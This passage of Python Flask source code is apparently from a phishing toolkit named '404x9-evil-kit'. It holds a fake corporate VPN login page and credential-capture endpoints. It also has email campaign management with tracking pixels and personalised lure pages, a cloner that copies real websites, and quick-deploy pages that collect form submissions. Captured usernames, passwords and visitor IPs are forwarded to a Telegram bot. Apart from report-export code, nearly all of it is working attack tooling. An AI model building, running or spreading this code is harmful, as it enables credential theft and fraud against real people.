        'label{color:rgba(255,255,255,.7);font-size:13px;display:block;margin-bottom:5px}'
        'input{width:100%;padding:10px 14px;background:rgba(255,255,255,.08);border:1px solid rgba(255,255,255,.15);border-radius:6px;color:#fff;font-size:14px;margin-bottom:16px;outline:none}'
        'input:focus{border-color:#4a9eff}'
        'button{width:100%;padding:12px;background:linear-gradient(90deg,#4a9eff,#0078d4);color:#fff;border:none;border-radius:6px;font-size:15px;cursor:pointer;font-weight:600}'
        '.ico{text-align:center;font-size:40px;margin-bottom:16px}</style>'
        '</head><body><div class="card"><div class="ico">🔒</div>'
        '<h2>Corporate VPN</h2><div class="sub">Secure Remote Access Portal</div>'
        '<form method="POST" action="/api/phish/capture">'
        '<label>Username</label><input name="username" placeholder="domain\\username" required>'
        '<label>Password</label><input name="password" type="password" placeholder="••••••••" required>'
        '<button type="submit">Connect</button></form></div></body></html>'
    ),
}

# ── Telegram exfil config ─────────────────────────────────────────────────────
def _tg_send(text):
    """Fire-and-forget Telegram message. Runs in a daemon thread."""
    with _tg_lock:
        cfg = dict(_tg_config)
    if not cfg['enabled'] or not cfg['token'] or not cfg['chat_id']:
        return
    import urllib.request, urllib.parse
    def _worker():
        try:
            url  = 'https://api.telegram.org/bot' + cfg['token'] + '/sendMessage'
            body = urllib.parse.urlencode({'chat_id': cfg['chat_id'],
                                           'text': text[:4096],
                                           'parse_mode': 'HTML'}).encode()
            req  = urllib.request.Request(url, data=body, method='POST')
            urllib.request.urlopen(req, timeout=10)
        except Exception:
            pass
    threading.Thread(target=_worker, daemon=True).start()

@app.route('/api/tg/config', methods=['GET', 'POST'])
def tg_config():
    global _tg_config
    if request.method == 'POST':
        d = request.json or {}
        with _tg_lock:
            if 'token'   in d: _tg_config['token']   = str(d['token'])[:200]
            if 'chat_id' in d: _tg_config['chat_id']  = str(d['chat_id'])[:50]
            if 'enabled' in d: _tg_config['enabled']  = bool(d['enabled'])
        _save_state()
        return jsonify({'ok': True})
    with _tg_lock:
        safe = {'enabled': _tg_config['enabled'],
                'token_set': bool(_tg_config['token']),
                'chat_id_set': bool(_tg_config['chat_id'])}
    return jsonify(safe)

@app.route('/api/tg/test', methods=['POST'])
def tg_test():
    _tg_send('<b>\U0001f512 Test</b>\nConexion exitosa desde 404x9.')
    return jsonify({'ok': True})

# ── Basic creds store (backwards-compat) ──────────────────────────────────────
@app.route('/api/phish/creds')
def phish_get_creds():
    with phish_lock:
        return jsonify({'creds': list(phish_creds)})

@app.route('/api/phish/clear', methods=['POST'])
def phish_clear_creds():
    with phish_lock:
        phish_creds.clear()
    _save_state()
    return jsonify({'ok': True})

@app.route('/api/phish/capture', methods=['GET', 'POST'])
def phish_capture():
    """Credential capture endpoint (supports GET + POST). Updates campaign stats."""
    data         = request.form.to_dict() if request.method == 'POST' else {}
    data['ip']   = request.remote_addr
    data['ts']   = datetime.datetime.now().isoformat()
    data['ua']   = request.headers.get('User-Agent', '')[:200]
    track_id     = request.args.get('track_id', '')
    redirect_url = _safe_redirect(request.args.get('redirect', ''))

    if track_id:
        data['track_id'] = track_id
        cid = ''
        with track_lock:
            tr  = phish_tracking.get(track_id, {})
            cid = tr.get('campaign_id', '')
            data['email_target'] = tr.get('email', '')
            data['name_target']  = tr.get('name', '')
        if cid:
            with camp_lock:
                if cid in campaigns:
                    campaigns[cid]['stats']['captured'] += 1
                    for t in campaigns[cid]['targets']:
                        if t.get('track_id') == track_id:
                            t['status']   = 'captured'
                            t['captured'] = {k: v for k, v in data.items()
                                             if k not in ('ua',)}
                            break
        _log_phish('[CAPTURED] ' + data.get('email_target','?') +
                   ' u=' + data.get('username', data.get('email', '?')) +
                   ' ip=' + data['ip'], 'crit')

    with phish_lock:
        phish_creds.append(data)
    _save_state()

    # Forward to Telegram (server-side, token never exposed to client)
    def _fmt_tg(d):
        skip = {'ua', 'ts', 'template', 'track_id'}
        lines = ['<b>&#127919; CAPTURE</b>  <code>' + d.get('ip','?') + '</code>',
                 '<b>Page:</b> ' + d.get('page', d.get('template','?')),
                 '<b>URL:</b> '  + d.get('url', '?')[:120]]
        for k, v in d.items():
            if k not in skip and v and k != 'ip':
                lines.append('<b>' + k + ':</b> <code>' + str(v)[:200] + '</code>')
        return '\n'.join(lines)
    _tg_send(_fmt_tg(data))

    return '<script>window.location="' + redirect_url + '"</script>', 200

@app.route('/api/phish/page/<template_name>')
def phish_page(template_name):
    """Serve a built-in phishing page (no campaign context)."""
    tmpl = PHISH_TEMPLATES.get(template_name, PHISH_TEMPLATES['generic'])
    return tmpl, 200, {'Content-Type': 'text/html; charset=utf-8'}

@app.route('/api/phish/templates')
def phish_templates_api():
    return jsonify({'templates': list(PHISH_TEMPLATES.keys())})

# ── Tracking Pixel ─────────────────────────────────────────────────────────────
@app.route('/api/phish/px/<track_id>')
def phish_pixel(track_id):
    now = datetime.datetime.now().isoformat()
    cid = None
    with track_lock:
        if track_id in phish_tracking:
            tr = phish_tracking[track_id]
            if not tr.get('opened'):
                tr['opened']  = True
                tr['open_ts'] = now
                tr['open_ip'] = request.remote_addr
                tr['open_ua'] = request.headers.get('User-Agent', '')[:200]
            cid = tr.get('campaign_id')
    if cid:
        with camp_lock:
            if cid in campaigns:
                campaigns[cid]['stats']['opened'] += 1
                for t in campaigns[cid]['targets']:
                    if t.get('track_id') == track_id and t['status'] in ('sent', 'pending'):
                        t['status']  = 'opened'
                        t['open_ts'] = now
                        t['open_ip'] = request.remote_addr
                        break
    _log_phish('[OPEN] track=' + track_id[:8] + ' ip=' + request.remote_addr, 'ok')
    return PIXEL_GIF, 200, {
        'Content-Type': 'image/gif',
        'Cache-Control': 'no-store, no-cache, must-revalidate',
        'X-Content-Type-Options': 'nosniff'
    }

# ── Landing Page ───────────────────────────────────────────────────────────────
@app.route('/api/phish/land/<track_id>')
def phish_landing(track_id):
    """Serve personalised phishing page for a tracked target."""
    now          = datetime.datetime.now().isoformat()
    cid          = ''
    redirect_url = 'https://google.com'
    with track_lock:
        tr  = phish_tracking.get(track_id, {})
        cid = tr.get('campaign_id', '')

    html = ''
    with camp_lock:
        camp = campaigns.get(cid, {})
        redirect_url = camp.get('redirect_url', 'https://google.com')
        clone_id     = camp.get('clone_id', '')
        tmpl_name    = camp.get('template', 'generic')
        custom       = camp.get('custom_html', '')
        if cid in campaigns:
            campaigns[cid]['stats']['clicked'] += 1
            for t in campaigns[cid]['targets']:
                if t.get('track_id') == track_id:
                    if t['status'] in ('sent', 'opened', 'pending'):
                        t['status'] = 'clicked'
                    t['click_ts'] = now
                    break

    if clone_id:
        with clone_lock:
            c    = cloned_sites.get(clone_id, {})
            html = c.get('html', '')
    if not html and custom:
        html = custom
    if not html:
        html = PHISH_TEMPLATES.get(tmpl_name, PHISH_TEMPLATES['generic'])

    # Variable substitution
    with track_lock:
        tr = phish_tracking.get(track_id, {})
    html = html.replace('{{email}}', tr.get('email', ''))
    html = html.replace('{{name}}',  tr.get('name',  ''))
    html = html.replace('{{track_id}}', track_id)

    html = _build_landing(html, track_id, redirect_url)
    _log_phish('[CLICK] track=' + track_id[:8] + ' ip=' + request.remote_addr, 'warn')
    return html, 200, {'Content-Type': 'text/html; charset=utf-8'}

# ── Campaign CRUD ──────────────────────────────────────────────────────────────
@app.route('/api/campaign/create', methods=['POST'])
def campaign_create():
    data = request.json or {}
    cid  = uuid.uuid4().hex[:8]
    now  = datetime.datetime.now().isoformat()
    camp = {
        'id': cid,
        'name':         data.get('name', 'Campaign-' + cid[:4]),
        'status':       'created',
        'template':     data.get('template', 'generic'),
        'custom_html':  data.get('custom_html', ''),
        'clone_id':     data.get('clone_id', ''),
        'redirect_url': data.get('redirect_url', 'https://google.com'),
        'smtp_host':    data.get('smtp_host', ''),
        'smtp_port':    data.get('smtp_port', '25'),
        'smtp_user':    data.get('smtp_user', ''),
        'smtp_pass':    data.get('smtp_pass', ''),
        'smtp_tls':     data.get('smtp_tls', False),
        'from_name':    data.get('from_name', 'IT Support'),
        'from_email':   data.get('from_email', ''),
        'subject':      data.get('subject', 'Action Required'),
        'email_body':   data.get('email_body', ''),
        'targets':      [],
        'created_at':   now,
        'started_at':   None,
        'stopped_at':   None,
        'stats': {'total': 0, 'sent': 0, 'opened': 0, 'clicked': 0, 'captured': 0},
    }
    with camp_lock:
        campaigns[cid] = camp
    _log_phish('Campaign created: ' + camp['name'] + ' [' + cid + ']')
    return jsonify({'id': cid, 'campaign': camp})

@app.route('/api/campaign/list')
def campaign_list():
    with camp_lock:
        return jsonify({'campaigns': list(campaigns.values())})

@app.route('/api/campaign/<cid>', methods=['GET'])
def campaign_get(cid):
    with camp_lock:
        c = campaigns.get(cid)
    if not c:
        return jsonify({'error': 'Not found'}), 404
    return jsonify(c)

@app.route('/api/campaign/<cid>', methods=['DELETE'])
def campaign_delete(cid):
    with camp_lock:
        c = campaigns.pop(cid, None)
    if c:
        _log_phish('Campaign deleted: ' + (c.get('name') or cid))
    return jsonify({'ok': True})

@app.route('/api/campaign/<cid>/update', methods=['POST'])
def campaign_update(cid):
    data = request.json or {}
    fields = ('name','template','custom_html','clone_id','redirect_url',
              'smtp_host','smtp_port','smtp_user','smtp_pass','smtp_tls',
              'from_name','from_email','subject','email_body')
    with camp_lock:
        if cid not in campaigns:
            return jsonify({'error': 'Not found'}), 404
        for k in fields:
            if k in data:
                campaigns[cid][k] = data[k]
    return jsonify({'ok': True})

@app.route('/api/campaign/<cid>/start', methods=['POST'])
def campaign_start(cid):
    now = datetime.datetime.now().isoformat()
    with camp_lock:
        if cid not in campaigns:
            return jsonify({'error': 'Not found'}), 404
        campaigns[cid]['status']     = 'running'
        campaigns[cid]['started_at'] = now
        name = campaigns[cid]['name']
    _log_phish('Campaign started: ' + name, 'ok')
    return jsonify({'ok': True})

@app.route('/api/campaign/<cid>/stop', methods=['POST'])
def campaign_stop(cid):
    now = datetime.datetime.now().isoformat()
    with camp_lock:
        if cid not in campaigns:
            return jsonify({'error': 'Not found'}), 404
        campaigns[cid]['status']     = 'stopped'
        campaigns[cid]['stopped_at'] = now
        name = campaigns[cid]['name']
    _log_phish('Campaign stopped: ' + name, 'warn')
    return jsonify({'ok': True})

# ── Target Management ──────────────────────────────────────────────────────────
@app.route('/api/campaign/<cid>/targets/add', methods=['POST'])
def campaign_add_targets(cid):
    data    = request.json or {}
    targets = data.get('targets', [])
    added   = []
    with camp_lock:
        if cid not in campaigns:
            return jsonify({'error': 'Not found'}), 404
        for t in targets:
            email = (t.get('email') or '').strip()
            if not email:
                continue
            tid    = uuid.uuid4().hex[:12]
            target = {
                'id':       tid,
                'email':    email,
                'name':     (t.get('name') or email.split('@')[0]),
                'status':   'pending',
                'track_id': tid,
                'sent_at':  None, 'open_ts': None, 'open_ip': None,
                'open_ua':  None, 'click_ts': None, 'captured': None,
            }
            campaigns[cid]['targets'].append(target)
            campaigns[cid]['stats']['total'] += 1
            added.append(target)
    with track_lock:
        for t in added:
            phish_tracking[t['track_id']] = {
                'campaign_id': cid,
                'target_id':   t['id'],
                'email':       t['email'],
                'name':        t['name'],
                'opened':      False,
                'open_ts':     None,
                'open_ip':     None,
                'open_ua':     None,
            }
    _log_phish('Added ' + str(len(added)) + ' targets to [' + cid + ']')
    return jsonify({'added': len(added)})

@app.route('/api/campaign/<cid>/targets/clear', methods=['POST'])
def campaign_clear_targets(cid):
    with camp_lock:
        if cid not in campaigns:
            return jsonify({'error': 'Not found'}), 404
        old = len(campaigns[cid]['targets'])
        campaigns[cid]['targets'] = []
        campaigns[cid]['stats']   = {'total': 0, 'sent': 0, 'opened': 0, 'clicked': 0, 'captured': 0}
    return jsonify({'cleared': old})

@app.route('/api/campaign/<cid>/target/<tid>/sent', methods=['POST'])
def target_mark_sent(cid, tid):
    now = datetime.datetime.now().isoformat()
    with camp_lock:
        if cid in campaigns:
            for t in campaigns[cid]['targets']:
                if t['id'] == tid and t['status'] == 'pending':
                    t['status']  = 'sent'
                    t['sent_at'] = now
                    campaigns[cid]['stats']['sent'] += 1
                    break
    return jsonify({'ok': True})

# ── Tracker & Logs ─────────────────────────────────────────────────────────────
@app.route('/api/campaign/tracker')
def campaign_tracker():
    """All targets across campaigns, sorted by most recent activity."""
    result = []
    with camp_lock:
        for camp in campaigns.values():
            host = request.host or 'localhost:5000'
            for t in camp.get('targets', []):
                result.append({
                    'campaign_id':     camp['id'],
                    'campaign_name':   camp['name'],
                    'campaign_status': camp['status'],
                    'email':    t['email'],
                    'name':     t['name'],
                    'status':   t['status'],
                    'track_id': t.get('track_id', ''),
                    'sent_at':  t.get('sent_at'),
                    'open_ts':  t.get('open_ts'),
                    'open_ip':  t.get('open_ip'),
                    'click_ts': t.get('click_ts'),
                    'captured': t.get('captured') is not None,
                    'link': 'http://' + host + '/api/phish/land/' + t.get('track_id', ''),
                })
    result.sort(
        key=lambda x: x.get('click_ts') or x.get('open_ts') or x.get('sent_at') or '',
        reverse=True
    )
    return jsonify({'targets': result})

@app.route('/api/phish/logs')
def phish_logs():
    since = request.args.get('since', '')
    with clog_lock:
        logs = [l for l in _camp_logs if (not since or l['ts'] > since)]
    return jsonify({'logs': logs[-200:]})

# ── Site Cloner ────────────────────────────────────────────────────────────────
@app.route('/api/phish/clone_site', methods=['POST'])
def phish_clone_site():
    data = request.json or {}
    url  = (data.get('url') or '').strip()
    if not url:
        return jsonify({'error': 'No URL provided'}), 400
    if not url.startswith(('http://', 'https://')):
        url = 'https://' + url
    try:
        import urllib.request as _ur
        import urllib.parse   as _up
        import re as _re
        req = _ur.Request(url, headers={
            'User-Agent':      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept':          'text/html,application/xhtml+xml,*/*;q=0.9',
            'Accept-Language': 'en-US,en;q=0.9',
        })
        with _ur.urlopen(req, timeout=15) as resp:
            final_url = resp.url
            raw       = resp.read(5_000_000)   # max 5 MB

        try:
            html = raw.decode('utf-8')
        except UnicodeDecodeError:
            html = raw.decode('latin-1', errors='replace')

        parsed = _up.urlparse(final_url)
        base   = parsed.scheme + '://' + parsed.netloc

        # Make relative paths absolute
        html = _re.sub(r'((?:href|src|action)=")(/[^"]*)',
                       lambda m: m.group(1) + base + m.group(2), html)
        html = _re.sub(r"((?:href|src|action)=')(/[^']*)",
                       lambda m: m.group(1) + base + m.group(2), html)
        # Protocol-relative
        html = _re.sub(r'((?:href|src)=")(//)',
                       lambda m: m.group(1) + parsed.scheme + ':', html)

        clone_id = uuid.uuid4().hex[:8]
        with clone_lock:
            cloned_sites[clone_id] = {
                'id':         clone_id,
                'url':        final_url,
                'html':       html,
                'size':       len(html),
                'created_at': datetime.datetime.now().isoformat(),
            }
        _log_phish('Cloned: ' + final_url + ' [' + clone_id + '] ' + str(len(html)) + 'B', 'ok')
        return jsonify({'clone_id': clone_id, 'url': final_url, 'size': len(html)})
    except Exception as e:
        _log_phish('Clone failed: ' + url + ' — ' + str(e), 'err')
        return jsonify({'error': str(e)}), 500

@app.route('/api/phish/clones')
def phish_clones():
    with clone_lock:
        result = [{'id': c['id'], 'url': c['url'], 'size': c['size'], 'created_at': c['created_at']}
                  for c in cloned_sites.values()]
    return jsonify({'clones': result})

@app.route('/api/phish/clone/<clone_id>/preview')
def phish_clone_preview(clone_id):
    with clone_lock:
        c = cloned_sites.get(clone_id)
    if not c:
        return 'Clone not found', 404
    return c['html'], 200, {'Content-Type': 'text/html; charset=utf-8'}


# ── Quick-deploy pages  (/p/<id>) ─────────────────────────────────────────────
@app.route('/api/phish/deploy', methods=['POST'])
def phish_deploy():
    """Store an HTML page and return a clean public URL (/p/<id>)."""
    data    = request.json or {}
    html    = data.get('html', '').strip()
    name    = data.get('name', 'page')[:80]
    if not html:
        return jsonify({'error': 'html required'}), 400
    page_id = uuid.uuid4().hex[:8]
    now     = datetime.datetime.now().isoformat()
    redirect_url = data.get('redirect_url', '').strip() or 'https://google.com'
    with deploy_lock:
        deployed_pages[page_id] = {
            'html':         html,
            'name':         name,
            'active':       True,
            'created_at':   now,
            'hits':         0,
            'redirect_url': redirect_url,
        }
    _log_phish('[DEPLOY] id=' + page_id + ' name=' + name, 'info')
    _save_state()
    return jsonify({'id': page_id, 'url': '/p/' + page_id})

@app.route('/api/phish/deploy/<page_id>', methods=['POST'])
def phish_deploy_stop(page_id):
    """Toggle active state of a deployed page."""
    data = request.json or {}
    with deploy_lock:
        if page_id not in deployed_pages:
            return jsonify({'error': 'not found'}), 404
        deployed_pages[page_id]['active'] = data.get('active', False)
    _save_state()
    return jsonify({'ok': True})

@app.route('/p/<page_id>', methods=['GET', 'POST'])
def serve_deployed_page(page_id):
    """Serve a quick-deployed phishing page and capture any form submissions."""
    with deploy_lock:
        page = deployed_pages.get(page_id)
    if not page:
        return 'Not found', 404
    if not page.get('active', True):
        return 'This page is no longer available.', 410

    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    ua = request.headers.get('User-Agent', '')[:120]

    if request.method == 'POST':
        # Collect form data — flatten MultiDict, skip empty values
        data = {k: v for k, v in request.form.items() if v}
        # Also grab JSON body if sent that way (JS fetch payloads)
        if not data and request.is_json:
            data = request.get_json(silent=True) or {}
        with deploy_lock:
            deployed_pages[page_id]['hits'] += 1
        _log_phish('[SUBMIT] page=' + page_id + ' ip=' + ip + ' data=' + str(data)[:300], 'warn')
        # Forward to Telegram
        def _fmt_page(d, pid, nm):
            lines = ['<b>&#127919; SUBMIT</b>  <code>' + ip + '</code>',
                     '<b>Page:</b> ' + nm + '  <code>' + pid + '</code>']
            for k, v in d.items():
                if v: lines.append('<b>' + k + ':</b> <code>' + str(v)[:200] + '</code>')
            return '\n'.join(lines)
        _tg_send(_fmt_page(data, page_id, page.get('name', page_id)))
        # Log as phish cred so it appears in the LOGS tab
        with phish_lock:
            phish_creds.append({
                'ts':       datetime.datetime.now().isoformat(),
                'page_id':  page_id,
                'page':     page.get('name', page_id),
                'ip':       ip,
                'ua':       ua,
                'data':     data,
            })
        # Redirect to the real site being spoofed
        redirect_to = page.get('redirect_url') or data.get('redirect') or 'https://google.com'
        from flask import redirect as flask_redirect
        return flask_redirect(redirect_to, 302)

    # GET — serve the page
    with deploy_lock:
        deployed_pages[page_id]['hits'] += 1
    _log_phish('[HIT] page=' + page_id + ' ip=' + ip + ' ua=' + ua[:80], 'info')
    return page['html'], 200, {'Content-Type': 'text/html; charset=utf-8'}

# ═══════════════════════════════════════════════════════════════════════════════
# ── REPORTS SYSTEM ──────────────────────────────────────────────────────────
# ═══════════════════════════════════════════════════════════════════════════════
_REPORTS_FILE = os.path.join(_DATA_DIR, 'reports.json')
_reports      = {}
_rpt_lock     = threading.Lock()

def _rpt_load():
    if not os.path.isfile(_REPORTS_FILE):
        return
    try:
        with open(_REPORTS_FILE, 'r', encoding='utf-8') as f:
            _reports.update(json.load(f))
        print(f'[reports] loaded {len(_reports)} report(s)')
    except Exception as e:
        print('[reports] load error:', e)

def _rpt_save():
    try:
        with _rpt_lock:
            data = dict(_reports)
        _atomic_json_dump(_REPORTS_FILE, data)
    except Exception as e:
        print('[reports] save error:', e)

@app.route('/api/reports', methods=['GET'])
def api_reports_list():
    with _rpt_lock:
        items = sorted(_reports.values(), key=lambda r: r.get('timestamp', ''), reverse=True)
    return jsonify({'ok': True, 'reports': items})

@app.route('/api/reports/save', methods=['POST'])
def api_reports_save():
    data = request.json or {}
    rid  = uuid.uuid4().hex[:8]
    now  = datetime.datetime.now()
    report = {
        'id':               rid,
        'timestamp':        now.isoformat(),
        'tool':             str(data.get('tool', 'unknown'))[:80],
        'command':          str(data.get('command', ''))[:2000],
        'target':           str(data.get('target', ''))[:200],
        'credentials_used': data.get('credentials_used') or {},
        'raw_output':       str(data.get('raw_output', ''))[:200000],
        'parsed_html':      str(data.get('parsed_html', ''))[:500000],
        'summary':          str(data.get('summary', ''))[:1000],
        'findings':         list(data.get('findings') or [])[:50],
        'indicators':       list(data.get('indicators') or [])[:30],
        'errors':           list(data.get('errors') or [])[:30],
        'evidence':         list(data.get('evidence') or [])[:20],
    }
    with _rpt_lock:
        _reports[rid] = report
    threading.Thread(target=_rpt_save, daemon=True).start()
    return jsonify({'ok': True, 'id': rid})

@app.route('/api/reports/<rid>', methods=['GET'])
def api_reports_get(rid):
    with _rpt_lock:
        r = _reports.get(rid)
    if not r:
        return jsonify({'error': 'not found'}), 404
    return jsonify({'ok': True, 'report': r})

@app.route('/api/reports/<rid>', methods=['DELETE'])
def api_reports_delete(rid):
    with _rpt_lock:
        _reports.pop(rid, None)
    threading.Thread(target=_rpt_save, daemon=True).start()
    return jsonify({'ok': True})

@app.route('/api/reports', methods=['DELETE'])
def api_reports_clear():
    with _rpt_lock:
        _reports.clear()
    threading.Thread(target=_rpt_save, daemon=True).start()
    return jsonify({'ok': True})

@app.route('/api/reports/<rid>/raw')
def api_reports_raw(rid):
    with _rpt_lock:
        r = _reports.get(rid)
    if not r:
        return jsonify({'error': 'not found'}), 404
    ts    = datetime.datetime.fromisoformat(r['timestamp']).strftime('%Y%m%d_%H%M%S')
    fname = f"raw_{r['tool']}_{ts}.txt"
    return Response(r.get('raw_output', ''), mimetype='text/plain',
                    headers={'Content-Disposition': f'attachment; filename="{fname}"'})

@app.route('/api/reports/<rid>/parsed')
def api_reports_parsed_dl(rid):
    with _rpt_lock:
        r = _reports.get(rid)
    if not r:
        return jsonify({'error': 'not found'}), 404
    ts      = datetime.datetime.fromisoformat(r['timestamp']).strftime('%Y%m%d_%H%M%S')
    fname   = f"parsed_{r['tool']}_{ts}.json"
    payload = r.get('parsed_output') or {}
    return Response(json.dumps(payload, indent=2, default=str),
                    mimetype='application/json',
                    headers={'Content-Disposition': f'attachment; filename="{fname}"'})

class _DocxHtmlWriter:
    """Minimal HTML→docx converter: preserves tables, lists, and line structure."""
    def __init__(self, doc, pt=8):
        self.doc = doc
        self.pt  = pt
        self._rows    = []
        self._cur_row = None
        self._cur_cell= []
        self._in_tbl  = False
        self._in_cell = False
        self._in_list = False
        self._buf     = []

    def feed(self, html):
        from html.parser import HTMLParser
        import html as _hm
        w = self
        class _P(HTMLParser):
            def handle_starttag(self, tag, a): w._start(tag.lower())
            def handle_endtag(self, tag):      w._end(tag.lower())
            def handle_data(self, d):          w._data(d)
            def handle_entityref(self, n):     w._data(_hm.unescape(f'&{n};'))
            def handle_charref(self, n):
                w._data(chr(int(n[1:],16) if n.startswith('x') else int(n)))
        _P().feed(html or '')
        t = self._flush()
        if t: self._para(t)

    # ── helpers ──
    def _flush(self):
        t = ''.join(self._buf).strip()
        self._buf = []
        return t

    def _para(self, txt, bullet=False):
        from docx.shared import Pt
        if not txt: return
        p = self.doc.add_paragraph(style='List Bullet' if bullet else 'Normal')
        r = p.add_run(txt)
        r.font.name = 'Courier New'
        r.font.size = Pt(self.pt)

    def _flush_tbl(self):
        from docx.shared import Pt
        if not self._rows: return
        nc = max(len(r) for r in self._rows)
        t  = self.doc.add_table(rows=len(self._rows), cols=nc)
        t.style = 'Table Grid'
        for ri, row in enumerate(self._rows):
            for ci, txt in enumerate(row):
                if ci < nc:
                    cell = t.rows[ri].cells[ci]
                    cell.text = ''
                    run = cell.paragraphs[0].add_run(txt)
                    run.font.name = 'Courier New'
                    run.font.size = Pt(max(self.pt - 1, 6))
        self._rows = []

    # ── parser callbacks ──
    def _start(self, tag):
        if tag == 'table':
            t = self._flush()
            if t: self._para(t)
            self._in_tbl = True
            self._rows = []
        elif tag == 'tr':
            self._cur_row = []
        elif tag in ('td','th'):
            self._in_cell = True
            self._cur_cell = []
        elif tag == 'br':
            if self._in_cell: self._cur_cell.append('\n')
            else: self._buf.append('\n')
        elif tag in ('ul','ol'):
            t = self._flush()
            if t: self._para(t)
            self._in_list = True
        elif tag == 'li':
            self._buf = []

    def _end(self, tag):
        if tag == 'table':
            self._flush_tbl()
            self._in_tbl = False
        elif tag in ('td','th'):
            if self._cur_row is not None:
                self._cur_row.append(''.join(self._cur_cell).strip())
            self._in_cell = False
            self._cur_cell = []
        elif tag == 'tr':
            if self._cur_row is not None:
                self._rows.append(self._cur_row)
            self._cur_row = None
        elif tag == 'li':
            self._para(self._flush(), bullet=True)
        elif tag in ('ul','ol'):
            self._in_list = False
        elif tag in ('div','p') and not self._in_tbl and not self._in_cell:
            t = self._flush()
            if t and not self._in_list: self._para(t)

    def _data(self, d):
        if self._in_cell: self._cur_cell.append(d)
        else: self._buf.append(d)


@app.route('/api/reports/<rid>/export/docx')
def api_reports_docx(rid):
    with _rpt_lock:
        r = _reports.get(rid)
    if not r:
        return jsonify({'error': 'not found'}), 404
    try:
        from docx import Document
        from docx.shared import Pt, RGBColor
        from docx.enum.text import WD_ALIGN_PARAGRAPH
        import io as _io
        doc = Document()
        ts  = datetime.datetime.fromisoformat(r['timestamp']).strftime('%Y-%m-%d %H:%M:%S')
        t   = doc.add_heading('PENTEST REPORT — 404x9-evil-kit', 0)
        t.alignment = WD_ALIGN_PARAGRAPH.CENTER
        p   = doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        run = p.add_run(f"{r.get('tool','').upper()}  ·  {ts}  ·  ID: {r['id']}")
        run.font.color.rgb = RGBColor(0x22, 0x88, 0x44)
        doc.add_paragraph()
        doc.add_heading('Detalles de Ejecución', 1)
        tbl = doc.add_table(rows=0, cols=2)
        tbl.style = 'Table Grid'
        for lbl, val in [
            ('Herramienta', r.get('tool', '')),
            ('Target',      r.get('target', '')),
            ('Timestamp',   ts),
            ('Comando',     r.get('command', '')),
            ('Auth usada',  str(r.get('credentials_used', ''))),
        ]:
            row = tbl.add_row()
            row.cells[0].text = lbl
            row.cells[1].text = str(val)
        doc.add_paragraph()
        doc.add_heading('Resumen', 1)
        doc.add_paragraph(r.get('summary', ''))
        if r.get('findings'):
            doc.add_heading(f"Hallazgos ({len(r['findings'])})", 1)
            for fi in r['findings']:
                doc.add_paragraph(str(fi), style='List Bullet')
        if r.get('indicators'):
            doc.add_heading(f"Indicadores ({len(r['indicators'])})", 1)
            for ind in r['indicators']:
                doc.add_paragraph(str(ind), style='List Bullet')
        if r.get('errors'):
            doc.add_heading(f"Errores ({len(r['errors'])})", 1)
            for err in r['errors']:
                doc.add_paragraph(str(err), style='List Bullet')
        if r.get('evidence'):
            doc.add_heading(f"Evidencia ({len(r['evidence'])})", 1)
            for ev in r['evidence']:
                doc.add_paragraph(str(ev), style='List Bullet')
        parsed_html_raw = r.get('parsed_html', '')
        if parsed_html_raw:
            doc.add_heading('Output PARSED', 1)
            _DocxHtmlWriter(doc, pt=8).feed(parsed_html_raw[:200000])
        doc.add_heading('Output RAW Completo', 1)
        raw_p = doc.add_paragraph()
        raw_r = raw_p.add_run(r.get('raw_output', '')[:50000])
        raw_r.font.name = 'Courier New'
        raw_r.font.size = Pt(7)
        buf = _io.BytesIO()
        doc.save(buf)
        buf.seek(0)
        ts2   = datetime.datetime.fromisoformat(r['timestamp']).strftime('%Y%m%d_%H%M%S')
        fname = f"report_{r['tool']}_{ts2}.docx"
        return Response(
            buf.read(),
            mimetype='application/vnd.openxmlformats-officedocument.wordprocessingml.document',
            headers={'Content-Disposition': f'attachment; filename="{fname}"'}
        )
    except ImportError:
        return jsonify({'error': 'python-docx no instalado. Ejecuta: pip install python-docx'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/reports/<rid>/export/pdf')
def api_reports_pdf(rid):
    with _rpt_lock:
        r = _reports.get(rid)
    if not r:
        return jsonify({'error': 'not found'}), 404
    try:
        from weasyprint import HTML
        html_content = _build_report_html(r, auto_print=False)
        pdf_bytes = HTML(string=html_content, base_url=None).write_pdf()
        ts2   = datetime.datetime.fromisoformat(r['timestamp']).strftime('%Y%m%d_%H%M%S')
        fname = f"report_{r.get('tool','rpt')}_{ts2}.pdf"
        return Response(
            pdf_bytes,
            mimetype='application/pdf',
            headers={'Content-Disposition': f'inline; filename="{fname}"'}
        )
    except ImportError:
        return jsonify({'error': 'weasyprint no instalado. Ejecuta: pip install weasyprint'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/reports/<rid>/view')
def api_reports_view(rid):
    with _rpt_lock:
        r = _reports.get(rid)
    if not r:
        return 'Report not found', 404
    auto_print = request.args.get('print') == '1'
    return Response(_build_report_html(r, auto_print), mimetype='text/html; charset=utf-8')

_HTML_STRIP_RE = re.compile(r'<[^>]+>')
def _strip_html(html):
    """Strip HTML tags for plain-text use in Word/text exports."""
    txt = re.sub(r'<br\s*/?>', '\n', html or '', flags=re.IGNORECASE)
    txt = re.sub(r'<[^>]+>', ' ', txt)
    txt = re.sub(r'[ \t]{2,}', ' ', txt)
    return '\n'.join(l.strip() for l in txt.splitlines() if l.strip())

def _build_report_html(r, auto_print=False):
    ts      = datetime.datetime.fromisoformat(r['timestamp']).strftime('%Y-%m-%d %H:%M:%S')
    tool    = r.get('tool', '')
    target  = r.get('target', '')
    cmd     = r.get('command', '')
    creds   = r.get('credentials_used') or {}
    summary = r.get('summary', '')
    finds   = r.get('findings') or []
    inds    = r.get('indicators') or []
    errs    = r.get('errors') or []
    evids   = r.get('evidence') or []
    raw     = r.get('raw_output', '')
    parsed_html = r.get('parsed_html', '')

    def esc(s):
        return str(s).replace('&','&amp;').replace('<','&lt;').replace('>','&gt;').replace('"','&quot;')

    def mk_list(items, cls):
        if not items:
            return '<p class="none-msg">— ninguno —</p>'
        li = ''.join(f'<li class="li-{cls}">{esc(i)}</li>' for i in items)
        return f'<ul class="flist">{li}</ul>'

    cred_rows = ''
    if creds:
        for k, v in creds.items():
            cred_rows += f'<tr><td class="td-lbl">{esc(k)}</td><td>{esc(str(v))}</td></tr>'
    else:
        cred_rows = '<tr><td colspan="2" class="none-msg">— no registradas —</td></tr>'

    parsed_sec = ''
    if parsed_html:
